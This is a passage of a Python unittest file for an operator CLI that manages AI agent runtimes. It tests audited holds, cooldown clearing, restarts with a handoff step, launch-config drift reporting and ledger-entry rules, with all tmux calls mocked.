"""Tests for tools.harness — manual-override CLI for T-2967 (T-2953 BT4).

Command surface + ledger schema per notes/2026-08-18-t2953-phase1-spec.md
§Manual-override CLI. Every test uses a tempdir `root` (persona state) and a
tempdir `ledger_dir` — nothing here touches the real ~/.local/state/pantheon
tree or the real ledger/. `tools.harness._kill_tmux_session` is always
patched: no test invokes a real tmux binary.
"""

from __future__ import annotations

import contextlib
import dataclasses
import io
import json
import os
import signal
import shutil
import subprocess
import sys
import tempfile
import textwrap
import time
import unittest
from unittest.mock import patch
from datetime import datetime, timedelta, timezone
from pathlib import Path
from types import SimpleNamespace
from unittest import mock

from tools import harness
from tools import harness_launch_spec
from tools import harness_state as hs
from tools import ledger_shard
from tools import persona_bringup
from tools import seat_state
from tools.harness_adapter.types import HarnessLaunchConfig


REPO_ROOT = Path(__file__).resolve().parent.parent


def _freeze_skew_check(testcase):
    """T-4739: ORG-001 is enforced, and its ts rule wants the write-time clock.
    Fixtures that pin `_utc_now_ts` to a fixed day stay valid with the skew limit lifted."""
    patcher = mock.patch.object(ledger_shard, "TS_MAX_SKEW_SECONDS", 10**10)
    patcher.start()
    testcase.addCleanup(patcher.stop)


def _run(argv, *, root, ledger_dir):
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf), mock.patch("tools.harness._kill_tmux_session", return_value=False):
        code = harness.main(argv, root=root, ledger_dir=ledger_dir)
    return code, buf.getvalue()


def _run_capture_stderr(argv, *, root, ledger_dir, kill_return_value=False):
    """Like _run, but also captures stderr — needed for the error-path tests
    below (harness: error: ... messages go to stderr, not stdout)."""
    out_buf = io.StringIO()
    err_buf = io.StringIO()
    with (
        contextlib.redirect_stdout(out_buf),
        contextlib.redirect_stderr(err_buf),
        mock.patch("tools.harness._kill_tmux_session", return_value=kill_return_value),
    ):
        code = harness.main(argv, root=root, ledger_dir=ledger_dir)
    return code, out_buf.getvalue(), err_buf.getvalue()


def _without_org001_warnings(stderr: str) -> str:
    """`stderr` minus the T-4734 ORG-001 WARN lines from ledger_shard."""
    return "".join(
        line for line in stderr.splitlines(keepends=True)
        if not line.startswith("ledger: WARN ORG-001 ")
    )


def _read_ledger_entries(ledger_dir: Path) -> list[dict]:
    entries: list[dict] = []
    for path in sorted(ledger_dir.rglob("*.jsonl")):
        for line in path.read_text(encoding="utf-8").splitlines():
            if line.strip():
                entries.append(json.loads(line))
    return entries


class HarnessCliTestCase(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        base = Path(self._tmp.name)
        _freeze_skew_check(self)
        self.root = base / "state"
        self.ledger_dir = base / "ledger"
        self.root.mkdir()
        self.ledger_dir.mkdir()
        # Hermetic status: never read the host's real /var/lib/pantheon/oom/holds.json.
        patcher = mock.patch.object(harness, "_OOM_HOLDS_PATH", base / "no-oom-holds.json")
        patcher.start()
        self.addCleanup(patcher.stop)
        # ORG-106 L3a: never touch the real /var/lib/pantheon/oom-hold flag dir.
        self.hold_dir = base / "oom-hold"
        self.hold_dir.mkdir()
        flag_patcher = mock.patch.object(harness, "_OOM_HOLD_DIR", self.hold_dir)
        flag_patcher.start()
        self.addCleanup(flag_patcher.stop)

    def tearDown(self):
        self._tmp.cleanup()


class TestBuildParser(HarnessCliTestCase):
    def test_persona_and_command_required(self):
        parser = harness.build_parser()
        with self.assertRaises(harness.HarnessCliError):
            parser.parse_args([])

    def test_unknown_command_rejected(self):
        parser = harness.build_parser()
        with self.assertRaises(harness.HarnessCliError):
            parser.parse_args(["orchestrator", "not-a-command"])

    def test_dry_run_before_subcommand(self):
        parser = harness.build_parser()
        args = parser.parse_args(["--dry-run", "orchestrator", "status"])
        self.assertTrue(args.dry_run)

    def test_dry_run_after_subcommand(self):
        parser = harness.build_parser()
        args = parser.parse_args(["orchestrator", "restart", "--dry-run", "--reason", "x"])
        self.assertTrue(args.dry_run)

    def test_operator_override_parses(self):
        parser = harness.build_parser()
        args = parser.parse_args(["--operator", "operator", "orchestrator", "status"])
        self.assertEqual(args.operator, "operator")


class TestReasonEnforcement(HarnessCliTestCase):
    def test_status_does_not_require_reason(self):
        code, _out = _run(["orchestrator", "status"], root=self.root, ledger_dir=self.ledger_dir)
        self.assertEqual(code, 0)

    def test_restart_missing_reason_refused(self):
        code, out = _run(["orchestrator", "restart"], root=self.root, ledger_dir=self.ledger_dir)
        self.assertEqual(code, 2)
        self.assertEqual(_read_ledger_entries(self.ledger_dir), [])

    def test_clear_cooldown_missing_reason_refused(self):
        code, _out = _run(["orchestrator", "clear-cooldown", "--all"], root=self.root, ledger_dir=self.ledger_dir)
        self.assertEqual(code, 2)
        self.assertEqual(_read_ledger_entries(self.ledger_dir), [])

    def test_hold_missing_reason_refused(self):
        code, _out = _run(["orchestrator", "hold", "codex/interactive-chatgpt"], root=self.root, ledger_dir=self.ledger_dir)
        self.assertEqual(code, 2)

    def test_clear_hold_missing_reason_refused(self):
        code, _out = _run(["orchestrator", "clear-hold", "codex/interactive-chatgpt"], root=self.root, ledger_dir=self.ledger_dir)
        self.assertEqual(code, 2)


class TestArgShapeValidation(HarnessCliTestCase):
    def test_clear_cooldown_requires_exactly_one_of_runtime_or_all(self):
        code, _out = _run(
            ["orchestrator", "clear-cooldown", "codex/interactive-chatgpt", "--all", "--reason", "x"],
            root=self.root, ledger_dir=self.ledger_dir,
        )
        self.assertEqual(code, 2)

    def test_clear_cooldown_requires_at_least_one(self):
        code, _out = _run(["orchestrator", "clear-cooldown", "--reason", "x"], root=self.root, ledger_dir=self.ledger_dir)
        self.assertEqual(code, 2)

    def test_restart_clear_cooldown_requires_runtime(self):
        code, _out = _run(
            ["orchestrator", "restart", "--clear-cooldown", "--reason", "x"],
            root=self.root, ledger_dir=self.ledger_dir,
        )
        self.assertEqual(code, 2)

    def test_invalid_persona_rejected(self):
        code, _out = _run(["Orchestrator", "status"], root=self.root, ledger_dir=self.ledger_dir)
        self.assertEqual(code, 2)

    def test_invalid_runtime_rejected(self):
        code, _out = _run(
            ["orchestrator", "hold", "not-a-runtime", "--reason", "x"],
            root=self.root, ledger_dir=self.ledger_dir,
        )
        self.assertEqual(code, 2)

    def test_quarantine_land_drop_require_exactly_one_selector(self):
        for action in ("land", "drop"):
            with self.subTest(action=action, case="missing"):
                code, _out = _run(
                    ["orchestrator", "quarantine", action, "--reason", "x"],
                    root=self.root, ledger_dir=self.ledger_dir,
                )
                self.assertEqual(code, 2)
            with self.subTest(action=action, case="both"):
                code, _out = _run(
                    ["orchestrator", "quarantine", action, "entry", "--index", "1", "--reason", "x"],
                    root=self.root, ledger_dir=self.ledger_dir,
                )
                self.assertEqual(code, 2)

    def test_quarantine_index_is_positive_and_not_a_list_filter(self):
        code, _out = _run(
            ["orchestrator", "quarantine", "drop", "--index", "0", "--reason", "x"],
            root=self.root, ledger_dir=self.ledger_dir,
        )
        self.assertEqual(code, 2)
        code, _out = _run(
            ["orchestrator", "quarantine", "list", "--index", "1"],
            root=self.root, ledger_dir=self.ledger_dir,
        )
        self.assertEqual(code, 2)


class TestStatus(HarnessCliTestCase):
    def test_status_on_fresh_persona(self):
        code, out = _run(["orchestrator", "status"], root=self.root, ledger_dir=self.ledger_dir)
        self.assertEqual(code, 0)
        self.assertIn("orchestrator", out)
        self.assertIn("none recorded", out)

    def test_status_reports_holds_and_records(self):
        hs.write_last_attempt(
            "orchestrator",
            "codex/interactive-chatgpt",
            {
                "schema": hs.SCHEMA_LAST_ATTEMPT,
                "runtime": "codex/interactive-chatgpt",
                "outcome": "failed",
                "failure_class": "subscription_cap",
                "cooldown_until": "2099-01-01T00:00:00Z",
                "consecutive_failures": 1,
                "provenance": {"trigger": "controller-selection", "operator": None},
            },
            root=self.root,
        )
        hs.write_holds(
            "orchestrator",
            {"schema": hs.SCHEMA_HOLDS, "holds": {"claude/anthropic-code": {"set_ts": "t", "set_by": "operator:operator", "reason": "known broken"}}},
            root=self.root,
        )
        code, out = _run(["orchestrator", "status"], root=self.root, ledger_dir=self.ledger_dir)
        self.assertEqual(code, 0)
        self.assertIn("codex/interactive-chatgpt", out)
        self.assertIn("claude/anthropic-code", out)
        self.assertIn("known broken", out)

    def test_status_never_writes_ledger(self):
        _run(["orchestrator", "status"], root=self.root, ledger_dir=self.ledger_dir)
        self.assertEqual(_read_ledger_entries(self.ledger_dir), [])


class TestLaunchConfigStatus(HarnessCliTestCase):
    def _binding(
        self,
        *,
        harness_name: str = "claude",
        profile: str = "interactive",
        model: str | None = "model-a",
        native: dict | None = None,
    ) -> SimpleNamespace:
        launch = HarnessLaunchConfig(
            harness=harness_name,  # type: ignore[arg-type]
            profile=profile,
            executable=Path(f"/opt/pantheon/{harness_name}"),
            model=model,
            mode="interactive",
            meter="subscription",
            quota_source="app-server" if harness_name == "codex" else "statusline",
            native={} if native is None else native,
            sources=("test",),
        )
        return SimpleNamespace(persona="orchestrator", launch=launch)

    def _write_runtime(
        self,
        binding: SimpleNamespace,
        *,
        spec: object | None = None,
        digest: object | None = None,
        include_launch: bool = True,
        harness_name: str | None = None,
        profile: str | None = None,
    ) -> None:
        path = (
            self.root
            / "personas"
            / "orchestrator"
            / "runtime-controller"
            / "runtime.json"
        )
        path.parent.mkdir(parents=True, exist_ok=True)
        payload: dict[str, object] = {
            "harness": harness_name or binding.launch.harness,
            "profile": profile or binding.launch.profile,
        }
        if include_launch:
            resolved = (
                harness_launch_spec.canonical_launch_spec(binding.launch)
                if spec is None
                else spec
            )
            payload["launch_spec"] = resolved
            payload["launch_spec_digest"] = (
                harness_launch_spec.launch_spec_digest(resolved)
                if digest is None
                else digest
            )
        path.write_text(json.dumps(payload), encoding="utf-8")

    def _status(
        self,
        *,
        bindings: tuple[object, ...] | None = None,
        manifest_path: Path | None = None,
        repo_root: Path | None = None,
    ) -> tuple[int, str]:
        args = harness.build_parser().parse_args(["orchestrator", "status"])
        output = io.StringIO()
        with contextlib.redirect_stdout(output):
            code = harness._do_status(
                args,
                root=self.root,
                bindings=bindings,
                pane_probe=lambda _bindings: None,
                manifest_path=manifest_path,
                repo_root=repo_root or REPO_ROOT,
            )
        return code, output.getvalue()

    def test_status_reports_current_launch_config(self) -> None:
        binding = self._binding(native={"effort": "medium"})
        self._write_runtime(binding)
        code, output = self._status(bindings=(binding,))
        expected = harness_launch_spec.launch_spec_digest(
            harness_launch_spec.canonical_launch_spec(binding.launch)
        )
        self.assertEqual(code, 0)
        self.assertIn(
            f"launch config: CURRENT desired={expected} live={expected}",
            output,
        )
        self.assertNotIn("launch config: DRIFT", output)

    def test_status_reports_single_field_launch_drift(self) -> None:
        binding = self._binding(native={"effort": "medium"})
        live = harness_launch_spec.canonical_launch_spec(binding.launch)
        live["effort"] = "high"
        self._write_runtime(binding, spec=live)
        code, output = self._status(bindings=(binding,))
        self.assertEqual(code, 0)
        self.assertIn("launch config: DRIFT desired=", output)
        self.assertIn("live=", output)
        self.assertIn("effort: desired=medium live=high", output)

    def test_status_unrelated_manifest_change_stays_current(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            repo_root = Path(tmp)
            manifest = repo_root / "instance.yaml"
            shutil.copy2(REPO_ROOT / "instance.yaml", manifest)
            before_bytes = manifest.read_bytes()
            before = persona_bringup.load_binding(manifest, "orchestrator")
            manifest.write_text(
                manifest.read_text(encoding="utf-8")
                + "\n# T-6567 test: unrelated manifest bytes changed\n",
                encoding="utf-8",
            )
            after = persona_bringup.load_binding(manifest, "orchestrator")
            self.assertNotEqual(before_bytes, manifest.read_bytes())
            self.assertEqual(
                harness_launch_spec.canonical_launch_spec(before.launch),
                harness_launch_spec.canonical_launch_spec(after.launch),
            )
            self._write_runtime(before)
            code, output = self._status(
                manifest_path=manifest,
                repo_root=repo_root,
            )
        self.assertEqual(code, 0)
        self.assertIn("launch config: CURRENT", output)

    def test_status_legacy_runtime_record_is_unknown(self) -> None:
        binding = self._binding()
        self._write_runtime(binding, include_launch=False)
        code, output = self._status(bindings=(binding,))
        self.assertEqual(code, 0)
        self.assertIn("launch config: UNKNOWN", output)

    def test_status_malformed_launch_record_is_unknown(self) -> None:
        binding = self._binding()
        malformed = (
            ({"model": "only-one-key"}, "0" * 64),
            (
                {
                    "model": 1,
                    "effort": None,
                    "channels": None,
                    "permission_mode": "bypassPermissions",
                    "executable": "/opt/pantheon/claude",
                },
                "0" * 64,
            ),
        )
        for spec, digest in malformed:
            with self.subTest(spec=spec):
                self._write_runtime(binding, spec=spec, digest=digest)
                code, output = self._status(bindings=(binding,))
                self.assertEqual(code, 0)
                self.assertIn("launch config: UNKNOWN", output)

    def test_status_digest_content_mismatch_is_unknown(self) -> None:
        binding = self._binding(native={"effort": "medium"})
        live = harness_launch_spec.canonical_launch_spec(binding.launch)
        different = dict(live)
        different["effort"] = "high"
        self._write_runtime(
            binding,
            spec=live,
            digest=harness_launch_spec.launch_spec_digest(different),
        )
        code, output = self._status(bindings=(binding,))
        self.assertEqual(code, 0)
        self.assertIn("launch config: UNKNOWN", output)
        self.assertIn("does not match launch_spec", output)

    def test_status_desired_binding_load_failure_is_unknown(self) -> None:
        binding = self._binding()
        self._write_runtime(binding)
        code, output = self._status(
            manifest_path=self.root / "missing-instance.yaml",
            repo_root=self.root,
        )
        self.assertEqual(code, 0)
        self.assertIn("launch config: UNKNOWN", output)
        self.assertIn("desired binding load failed", output)
        self.assertLess(len(output), 4000)

    def test_status_desired_binding_ambiguity_or_no_match_is_unknown(self) -> None:
        binding = self._binding()
        self._write_runtime(binding)
        duplicate = SimpleNamespace(
            persona="orchestrator",
            launch=dataclasses.replace(binding.launch),
        )
        code, output = self._status(bindings=(binding, duplicate))
        self.assertEqual(code, 0)
        self.assertIn("launch config: UNKNOWN", output)
        self.assertIn("ambiguous", output)

        self._write_runtime(
            binding,
            harness_name="codex",
            profile="not-configured",
        )
        code, output = self._status(bindings=(binding,))
        self.assertEqual(code, 0)
        self.assertIn("launch config: UNKNOWN", output)
        self.assertIn("no exact", output)


class TestDryRunNeverMutates(HarnessCliTestCase):
    def _state_snapshot(self) -> set[str]:
        if not self.root.is_dir():
            return set()
        return {str(p.relative_to(self.root)) for p in self.root.rglob("*") if p.is_file()}

    def test_restart_dry_run_writes_nothing(self):
        before = self._state_snapshot()
        code, out = _run(
            ["orchestrator", "restart", "--dry-run", "--reason", "test"],
            root=self.root, ledger_dir=self.ledger_dir,
        )
        self.assertEqual(code, 0)
        self.assertEqual(self._state_snapshot(), before)
        self.assertEqual(_read_ledger_entries(self.ledger_dir), [])
        self.assertIn("dry-run", out)

    def test_clear_cooldown_dry_run_writes_nothing(self):
        hs.write_last_attempt(
            "orchestrator", "codex/interactive-chatgpt",
            {"schema": hs.SCHEMA_LAST_ATTEMPT, "runtime": "codex/interactive-chatgpt", "cooldown_until": "2099-01-01T00:00:00Z", "consecutive_failures": 2, "provenance": {}},
            root=self.root,
        )
        before_content = hs.load_last_attempt("orchestrator", "codex/interactive-chatgpt", root=self.root)
        code, _out = _run(
            ["orchestrator", "clear-cooldown", "codex/interactive-chatgpt", "--dry-run", "--reason", "test"],
            root=self.root, ledger_dir=self.ledger_dir,
        )
        self.assertEqual(code, 0)
        after_content = hs.load_last_attempt("orchestrator", "codex/interactive-chatgpt", root=self.root)
        self.assertEqual(before_content, after_content)
        self.assertEqual(_read_ledger_entries(self.ledger_dir), [])

    def test_hold_dry_run_writes_nothing(self):
        code, _out = _run(
            ["orchestrator", "hold", "codex/interactive-chatgpt", "--dry-run", "--reason", "test"],
            root=self.root, ledger_dir=self.ledger_dir,
        )
        self.assertEqual(code, 0)
        self.assertEqual(hs.load_holds("orchestrator", root=self.root), {"schema": hs.SCHEMA_HOLDS, "holds": {}})
        self.assertEqual(_read_ledger_entries(self.ledger_dir), [])

    def test_clear_hold_dry_run_writes_nothing(self):
        hs.write_holds(
            "orchestrator",
            {"schema": hs.SCHEMA_HOLDS, "holds": {"codex/interactive-chatgpt": {"set_ts": "t", "set_by": "operator:x", "reason": "r"}}},
            root=self.root,
        )
        code, _out = _run(
            ["orchestrator", "clear-hold", "codex/interactive-chatgpt", "--dry-run", "--reason", "test"],
            root=self.root, ledger_dir=self.ledger_dir,
        )
        self.assertEqual(code, 0)
        self.assertIn("codex/interactive-chatgpt", hs.load_holds("orchestrator", root=self.root)["holds"])
        self.assertEqual(_read_ledger_entries(self.ledger_dir), [])


class TestLedgerEntryShape(HarnessCliTestCase):
    def test_hold_lands_exact_schema_ledger_entry(self):
        code, _out = _run(
            ["--operator", "operator", "orchestrator", "hold", "codex/interactive-chatgpt", "--reason", "known broken"],
            root=self.root, ledger_dir=self.ledger_dir,
        )
        self.assertEqual(code, 0)
        entries = _read_ledger_entries(self.ledger_dir)
        self.assertEqual(len(entries), 1)
        entry = entries[0]
        # T-4737: ORG-001 fields; a human operator writes human:operator.
        self.assertEqual(
            set(entry),
            {"id", "ts", "agent", "action", "rationale", "justifies_via", "summary", "links"},
        )
        self.assertEqual(entry["agent"], "human:operator")
        self.assertIn("operator: operator", entry["rationale"])
        self.assertEqual(entry["justifies_via"], ["P4"])
        self.assertEqual(entry["action"], "harness_override")
        self.assertIn("known broken", entry["summary"])
        self.assertIn({"type": "persona", "ref": "orchestrator"}, entry["links"])
        self.assertIn({"type": "runtime", "ref": "codex/interactive-chatgpt"}, entry["links"])
        self.assertTrue(entry["id"].startswith(entry["ts"]))
        self.assertIn("harness-orchestrator-override-hold", entry["id"])

    def test_hold_actually_mutates_holds_file(self):
        import getpass

        _run(
            ["orchestrator", "hold", "codex/interactive-chatgpt", "--reason", "x"],
            root=self.root, ledger_dir=self.ledger_dir,
        )
        doc = hs.load_holds("orchestrator", root=self.root)
        self.assertIn("codex/interactive-chatgpt", doc["holds"])
        self.assertEqual(doc["holds"]["codex/interactive-chatgpt"]["set_by"], f"operator:{getpass.getuser()}")

    def test_clear_hold_lands_ledger_entry_and_removes_hold(self):
        hs.write_holds(
            "orchestrator",
            {"schema": hs.SCHEMA_HOLDS, "holds": {"codex/interactive-chatgpt": {"set_ts": "t", "set_by": "operator:x", "reason": "r"}}},
            root=self.root,
        )
        code, _out = _run(
            ["orchestrator", "clear-hold", "codex/interactive-chatgpt", "--reason", "resolved"],
            root=self.root, ledger_dir=self.ledger_dir,
        )
        self.assertEqual(code, 0)
        self.assertNotIn("codex/interactive-chatgpt", hs.load_holds("orchestrator", root=self.root)["holds"])
        entries = _read_ledger_entries(self.ledger_dir)
        self.assertEqual(len(entries), 1)
        self.assertIn("resolved", entries[0]["summary"])

    def test_clear_cooldown_all_lands_one_entry_no_runtime_link(self):
        hs.write_last_attempt(
            "orchestrator", "claude/anthropic-code",
            {"schema": hs.SCHEMA_LAST_ATTEMPT, "runtime": "claude/anthropic-code", "cooldown_until": "2099-01-01T00:00:00Z", "consecutive_failures": 1, "provenance": {}},
            root=self.root,
        )
        hs.write_last_attempt(
            "orchestrator", "codex/interactive-chatgpt",
            {"schema": hs.SCHEMA_LAST_ATTEMPT, "runtime": "codex/interactive-chatgpt", "cooldown_until": "2099-01-01T00:00:00Z", "consecutive_failures": 2, "provenance": {}},
            root=self.root,
        )
        code, _out = _run(
            ["orchestrator", "clear-cooldown", "--all", "--reason", "extra tokens bought"],
            root=self.root, ledger_dir=self.ledger_dir,
        )
        self.assertEqual(code, 0)
        entries = _read_ledger_entries(self.ledger_dir)
        self.assertEqual(len(entries), 1)
        self.assertNotIn("runtime", [link["type"] for link in entries[0]["links"]])
        self.assertIsNone(hs.load_last_attempt("orchestrator", "claude/anthropic-code", root=self.root)["cooldown_until"])
        self.assertIsNone(hs.load_last_attempt("orchestrator", "codex/interactive-chatgpt", root=self.root)["cooldown_until"])

    def test_restart_without_runtime_only_kills_tmux(self):
        hs.write_last_attempt(
            "orchestrator", "claude/anthropic-code",
            {"schema": hs.SCHEMA_LAST_ATTEMPT, "runtime": "claude/anthropic-code", "cooldown_until": "2099-01-01T00:00:00Z", "consecutive_failures": 1, "provenance": {}},
            root=self.root,
        )
        code, _out = _run(
            ["orchestrator", "restart", "--reason", "kick it back up"],
            root=self.root, ledger_dir=self.ledger_dir,
        )
        self.assertEqual(code, 0)
        # cooldown untouched — restart alone doesn't clear anything
        self.assertEqual(
            hs.load_last_attempt("orchestrator", "claude/anthropic-code", root=self.root)["cooldown_until"],
            "2099-01-01T00:00:00Z",
        )
        entries = _read_ledger_entries(self.ledger_dir)
        self.assertEqual(len(entries), 1)
        self.assertNotIn("runtime", [link["type"] for link in entries[0]["links"]])

    def test_restart_with_runtime_and_clear_cooldown(self):
        hs.write_last_attempt(
            "orchestrator", "claude/anthropic-code",
            {"schema": hs.SCHEMA_LAST_ATTEMPT, "runtime": "claude/anthropic-code", "cooldown_until": "2099-01-01T00:00:00Z", "consecutive_failures": 1, "provenance": {}},
            root=self.root,
        )
        code, out = _run(
            ["orchestrator", "restart", "--runtime", "claude/anthropic-code", "--clear-cooldown", "--reason", "bought extra tokens"],
            root=self.root, ledger_dir=self.ledger_dir,
        )
        self.assertEqual(code, 0)
        self.assertIsNone(hs.load_last_attempt("orchestrator", "claude/anthropic-code", root=self.root)["cooldown_until"])
        entries = _read_ledger_entries(self.ledger_dir)
        self.assertIn({"type": "runtime", "ref": "claude/anthropic-code"}, entries[0]["links"])
        self.assertIn("does not force selection", entries[0]["summary"] + out)

    def test_restart_with_runtime_no_clear_cooldown_leaves_cooldown(self):
        hs.write_last_attempt(
            "orchestrator", "codex/interactive-chatgpt",
            {"schema": hs.SCHEMA_LAST_ATTEMPT, "runtime": "codex/interactive-chatgpt", "cooldown_until": "2099-01-01T00:00:00Z", "consecutive_failures": 1, "provenance": {}},
            root=self.root,
        )
        code, _out = _run(
            ["orchestrator", "restart", "--runtime", "codex/interactive-chatgpt", "--reason", "try codex anyway"],
            root=self.root, ledger_dir=self.ledger_dir,
        )
        self.assertEqual(code, 0)
        self.assertEqual(
            hs.load_last_attempt("orchestrator", "codex/interactive-chatgpt", root=self.root)["cooldown_until"],
            "2099-01-01T00:00:00Z",
        )


class TestOperatorResolution(HarnessCliTestCase):
    def test_default_operator_is_current_unix_user(self):
        import getpass

        _run(["orchestrator", "hold", "codex/interactive-chatgpt", "--reason", "x"], root=self.root, ledger_dir=self.ledger_dir)
        entries = _read_ledger_entries(self.ledger_dir)
        agent, executor = harness.ledger_identity_for_operator(getpass.getuser())
        self.assertEqual(entries[0]["agent"], agent)
        self.assertEqual(entries[0].get("executor"), executor)
        self.assertIn(f"operator: {getpass.getuser()}", entries[0]["rationale"])

    def test_operator_flag_overrides(self):
        _run(
            ["--operator", "recovery", "orchestrator", "hold", "codex/interactive-chatgpt", "--reason", "x"],
            root=self.root, ledger_dir=self.ledger_dir,
        )
        entries = _read_ledger_entries(self.ledger_dir)
        # T-4737: a fleet seat writes its ORG-100 role id and seat slot.
        self.assertEqual(entries[0]["agent"], "head_system_orchestrator")
        self.assertEqual(entries[0]["executor"], "head-system-orchestrator")


class TestSharedRoleOperatorRefused(HarnessCliTestCase):
    def test_shared_role_id_as_operator_is_refused_before_anything_runs(self):
        # T-4737 (review F2): engineering_orchestrator is artisan AND mason.
        code, _out, err = _run_capture_stderr(
            ["--operator", "engineering_orchestrator", "orchestrator", "hold", "codex/interactive-chatgpt", "--reason", "x"],
            root=self.root, ledger_dir=self.ledger_dir,
        )
        self.assertEqual(code, 2)
        self.assertIn("shared by several seats", err)
        self.assertEqual(_read_ledger_entries(self.ledger_dir), [])


class TestTmuxKillWiring(HarnessCliTestCase):
    def test_restart_calls_kill_when_active_runtime_cache_present(self):
        active_path = hs.active_runtime_path("orchestrator", root=self.root)
        active_path.parent.mkdir(parents=True)
        active_path.write_text(
            json.dumps({"schema": hs.SCHEMA_ACTIVE_RUNTIME, "runtime": "claude/anthropic-code", "tmux_session": "agent-telegram-bot"}),
            encoding="utf-8",
        )
        buf = io.StringIO()
        # T-5804: hermetic. Without the probe patch this reached the REAL tmux, and an
        # account holding "agent-telegram-bot-fallback" prefix-matched the session name,
        # took the live-session handoff path and returned 2.
        with (
            contextlib.redirect_stdout(buf),
            mock.patch("tools.harness._tmux_session_live", return_value=False),
            mock.patch("tools.harness._kill_tmux_session", return_value=True) as killed,
        ):
            code = harness.main(["orchestrator", "restart", "--reason", "x"], root=self.root, ledger_dir=self.ledger_dir)
        self.assertEqual(code, 0)
        killed.assert_called_once_with("agent-telegram-bot", dry_run=False)

    def test_restart_skips_kill_when_no_active_runtime_cache(self):
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf), mock.patch("tools.harness._kill_tmux_session") as killed:
            code = harness.main(["orchestrator", "restart", "--reason", "x"], root=self.root, ledger_dir=self.ledger_dir)
        self.assertEqual(code, 0)
        killed.assert_not_called()


class TestTmuxTargetsAreExact(unittest.TestCase):
    """T-5804: tmux prefix-matches a bare session name, so every harness tmux probe
    and kill must name its session exactly (`=NAME`). Argv-level; no tmux is run."""

    def _argvs(self, fn):
        calls = []

        def fake_run(argv, **_kw):
            calls.append(list(argv))
            return mock.Mock(returncode=0, stdout="4242\tcmd", stderr="")

        with mock.patch("tools.harness.subprocess.run", side_effect=fake_run):
            fn()
        return calls

    def test_session_live_probe_is_exact(self):
        calls = self._argvs(lambda: harness._tmux_session_live("agent-telegram-bot"))
        self.assertEqual(calls, [["tmux", "has-session", "-t", "=agent-telegram-bot"]])

    def test_kill_probe_and_kill_and_pane_identity_are_exact(self):
        calls = self._argvs(lambda: harness._kill_tmux_session("X", dry_run=False))
        for argv in calls:
            self.assertIn(argv[3 if argv[1] != "display-message" else 4], ("=X", "=X:"), argv)
        self.assertIn(["tmux", "has-session", "-t", "=X"], calls)
        self.assertIn(["tmux", "kill-session", "-t", "=X"], calls)
        self.assertIn(["tmux", "display-message", "-p", "-t", "=X:", "#{pane_pid}\t#{pane_start_command}"], calls)


class TestRestartHandoffFirst(HarnessCliTestCase):
    """T-5069: restart of a live session asks for a fresh HANDOFF first."""

    def _seed_active(self):
        active_path = hs.active_runtime_path("orchestrator", root=self.root)
        active_path.parent.mkdir(parents=True)
        active_path.write_text(
            json.dumps({"schema": hs.SCHEMA_ACTIVE_RUNTIME, "runtime": "claude/anthropic-code", "tmux_session": "s1"}),
            encoding="utf-8",
        )

    def _run(self, extra, *, live=True, confirmed=True):
        from tools import handoff_first

        outcome = handoff_first.HandoffOutcome(confirmed, "no ack" if not confirmed else "ok", Path("/x/HANDOFF.md"))
        out, err = io.StringIO(), io.StringIO()
        with (
            contextlib.redirect_stdout(out), contextlib.redirect_stderr(err),
            mock.patch("tools.harness._tmux_session_live", return_value=live),
            mock.patch("tools.harness._request_handoff_first", return_value=outcome) as ask,
            mock.patch("tools.harness._kill_tmux_session", return_value=True) as kill,
        ):
            code = harness.main(
                ["orchestrator", "restart", "--reason", "x", *extra], root=self.root, ledger_dir=self.ledger_dir
            )
        return code, out.getvalue(), err.getvalue(), ask, kill

    def test_confirmed_handoff_then_kill(self):
        self._seed_active()
        code, out, _err, ask, kill = self._run([])
        self.assertEqual(code, 0)
        ask.assert_called_once_with("orchestrator")
        kill.assert_called_once()
        self.assertIn("fresh handoff confirmed", out)

    def test_unconfirmed_handoff_refuses_and_does_not_kill(self):
        self._seed_active()
        code, _out, err, ask, kill = self._run([], confirmed=False)
        self.assertEqual(code, 2)
        self.assertIn("--skip-handoff", err)
        kill.assert_not_called()
        self.assertEqual(_read_ledger_entries(self.ledger_dir), [])

    def test_skip_handoff_kills_without_asking(self):
        self._seed_active()
        code, out, _err, ask, kill = self._run(["--skip-handoff"], confirmed=False)
        self.assertEqual(code, 0)
        ask.assert_not_called()
        kill.assert_called_once()
        self.assertIn("handoff skipped", out)

    def test_no_live_session_no_handoff_request(self):
        self._seed_active()
        code, _out, _err, ask, kill = self._run([], live=False)
        self.assertEqual(code, 0)
        ask.assert_not_called()

    def test_dry_run_does_not_ask(self):
        self._seed_active()
        code, out, _err, ask, kill = self._run(["--dry-run"], confirmed=False)
        self.assertEqual(code, 0)
        ask.assert_not_called()
        self.assertIn("would ask the live session", out)


class TestLedgerIdCollisionRefusal(HarnessCliTestCase):
    """Reviewer REBOUND regression coverage (T-2967, agent/T-2967 3608995b8b
    -> fix): the ledger id is second-granularity and doesn't include the
    runtime, so two same-second mutating invocations for the same
    persona+verb collide. Before the fix, the handler (state write /
    tmux-kill) ran BEFORE the id-uniqueness check, so a collision meant the
    second override took effect live with zero ledger record — the exact
    "silent bypass MUST be impossible" outcome the ticket forbids. The fix
    moves the collision check before handler dispatch."""

    def test_second_same_second_hold_refused_before_any_state_mutation(self):
        with mock.patch("tools.harness._utc_now_ts", return_value="2026-08-18T12:00:00Z"):
            code1, _out1, _err1 = _run_capture_stderr(
                ["orchestrator", "hold", "claude/anthropic-code", "--reason", "first"],
                root=self.root, ledger_dir=self.ledger_dir,
            )
            code2, _out2, err2 = _run_capture_stderr(
                ["orchestrator", "hold", "codex/interactive-chatgpt", "--reason", "second"],
                root=self.root, ledger_dir=self.ledger_dir,
            )
        self.assertEqual(code1, 0)
        self.assertEqual(code2, 2)
        self.assertIn("already landed", err2)

        entries = _read_ledger_entries(self.ledger_dir)
        self.assertEqual(len(entries), 1)

        holds = hs.load_holds("orchestrator", root=self.root)["holds"]
        self.assertIn("claude/anthropic-code", holds)
        # This is the load-bearing assertion: the SECOND (refused) call's
        # hold must be entirely absent from state — proving the collision
        # check ran BEFORE the handler, not that a mutation happened and was
        # merely left unaudited.
        self.assertNotIn("codex/interactive-chatgpt", holds)

    def test_second_same_second_restart_does_not_kill_tmux(self):
        active_path = hs.active_runtime_path("orchestrator", root=self.root)
        active_path.parent.mkdir(parents=True)
        active_path.write_text(
            json.dumps(
                {
                    "schema": hs.SCHEMA_ACTIVE_RUNTIME,
                    "runtime": "claude/anthropic-code",
                    "tmux_session": "agent-telegram-bot",
                }
            ),
            encoding="utf-8",
